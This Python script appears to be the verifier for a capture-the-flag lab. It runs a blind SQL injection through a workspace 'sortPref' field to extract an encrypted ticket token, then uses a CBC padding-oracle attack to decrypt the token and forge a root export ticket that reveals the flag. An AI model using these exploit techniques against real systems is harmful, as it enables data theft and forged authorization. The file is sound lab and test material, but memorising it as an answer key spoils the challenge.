from concurrent.futures import ThreadPoolExecutor
import http.client
import json
import os
import threading
import urllib.parse

_TL = threading.local()


def _request_json(host: str, port: int, lab_host: str, method: str, path: str, body: dict | None = None) -> tuple[int, dict]:
    raw_body = json.dumps(body).encode("utf-8") if body is not None else None
    headers = {"Host": lab_host}
    if raw_body is not None:
        headers["Content-Type"] = "application/json"

    for attempt in range(2):
        conn = getattr(_TL, "conn", None)
        if conn is None:
            conn = http.client.HTTPConnection(host, port, timeout=6)
            _TL.conn = conn
        try:
            conn.request(method, path, body=raw_body, headers=headers)
            resp = conn.getresponse()
            raw = resp.read()
            return resp.status, json.loads(raw.decode("utf-8"))
        except (http.client.HTTPException, OSError, json.JSONDecodeError):
            try:
                conn.close()
            except Exception:
                pass
            _TL.conn = None
            if attempt == 1:
                raise
    raise RuntimeError("Unreachable HTTP retry loop")


def _probe_sql(host: str, port: int, lab_host: str, expr: str) -> bool:
    _, ws = _request_json(host, port, lab_host, "POST", "/api/workspaces", {"name": "p", "sortPref": expr})
    status, _ = _request_json(host, port, lab_host, "GET", f"/api/audit/report?ws={ws['id']}")
    return status == 200


def _extract_sql_string(pool: ThreadPoolExecutor, host: str, port: int, lab_host: str, subquery: str) -> str:
    lo, hi = 1, 200
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if _probe_sql(host, port, lab_host, f"(CASE WHEN LENGTH(({subquery}))>={mid} THEN id ELSE ABS(-9223372036854775808) END)"):
            lo = mid
        else:
            hi = mid - 1
    length = lo

    def _char_at(pos: int) -> str:
        if _probe_sql(
            host,
            port,
            lab_host,
            f"(CASE WHEN UNICODE(SUBSTR(({subquery}),{pos},1))>=97 THEN id ELSE ABS(-9223372036854775808) END)",
        ):
            c_lo, c_hi = 97, 102
        else:
            c_lo, c_hi = 48, 57
        while c_lo < c_hi:
            mid = (c_lo + c_hi + 1) // 2
            if _probe_sql(
                host,
                port,
                lab_host,
                f"(CASE WHEN UNICODE(SUBSTR(({subquery}),{pos},1))>={mid} THEN id ELSE ABS(-9223372036854775808) END)",
            ):
                c_lo = mid
            else:
                c_hi = mid - 1
        return chr(c_lo)

    return "".join(pool.map(_char_at, range(1, length + 1)))


def _padding_ok(host: str, port: int, lab_host: str, blob: bytes) -> tuple[bool, int, dict]:
    status, data = _request_json(host, port, lab_host, "POST", "/api/tickets/exchange", {"ticket": blob.hex()})
    return data.get("error") != "Decryption padding error", status, data


def _recover_intermediate(pool: ThreadPoolExecutor, host: str, port: int, lab_host: str, block: bytes) -> bytes:
    inter = bytearray(16)
    for pad_len in range(1, 17):
        idx = 16 - pad_len
        base_prefix = bytearray(16)
        for j in range(idx + 1, 16):
            base_prefix[j] = inter[j] ^ pad_len

        def _try_guess(guess: int) -> tuple[int, bool]:
            cand = bytearray(base_prefix)
            cand[idx] = guess
            ok, _, _ = _padding_ok(host, port, lab_host, bytes(cand) + block)
            if ok and pad_len == 1:
                disambig = bytearray(cand)
                disambig[idx - 1] ^= 1
                ok2, _, _ = _padding_ok(host, port, lab_host, bytes(disambig) + block)
                if not ok2:
                    return guess, False
            return guess, ok

        found = -1
        for start in range(0, 256, 32):
            results = list(pool.map(_try_guess, range(start, min(256, start + 32))))
            for guess, ok in results:
                if ok:
                    found = guess ^ pad_len
                    break
            if found >= 0:
                break
        if found < 0:
            raise RuntimeError(f"Padding oracle failed at byte {idx}")
        inter[idx] = found
    return bytes(inter)


def _xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "crypto-oracle.labs.localhost")
    u = urllib.parse.urlparse(proxy_url)
    host = u.hostname or "127.0.0.1"
    port = u.port or 80

    with ThreadPoolExecutor(max_workers=16) as pool:
        assert _probe_sql(
            host,
            port,
            lab_host,
            "(CASE WHEN (SELECT COUNT(*) FROM sqlite_master WHERE name='kms_vault_tickets')=1 THEN id ELSE ABS(-9223372036854775808) END)",
        )
        token_hex = _extract_sql_string(pool, host, port, lab_host, "SELECT token_hex FROM kms_vault_tickets WHERE id=1")
        seed_blob = bytes.fromhex(token_hex)
        assert len(seed_blob) == 48

        c1, c2 = seed_blob[16:32], seed_blob[32:48]
        inter2 = _recover_intermediate(pool, host, port, lab_host, c2)
        p2 = _xor_bytes(inter2, c1)
        pad_val = p2[-1]
        p2_clean = p2[:-pad_val].decode("utf-8", errors="ignore")
        nonce = p2_clean.split('"')[-2]
        assert len(nonce) == 8

        target_plain = json.dumps({"r": "kms_root", "o": "export", "n": nonce}, separators=(",", ":")).encode("utf-8")
        pad_need = 16 - (len(target_plain) % 16)
        padded_target = target_plain + bytes([pad_need] * pad_need)
        blocks = [padded_target[i : i + 16] for i in range(0, len(padded_target), 16)]

        curr_ct = os.urandom(16)
        forged_parts = [curr_ct]
        for blk in reversed(blocks):
            inter = _recover_intermediate(pool, host, port, lab_host, curr_ct)
            prev = _xor_bytes(inter, blk)
            forged_parts.insert(0, prev)
            curr_ct = prev
        forged_blob = b"".join(forged_parts)

        ok, status, res = _padding_ok(host, port, lab_host, forged_blob)
        assert ok and status == 200, res
        assert "EH{" in res["secret"]


if __name__ == "__main__":
    verify()
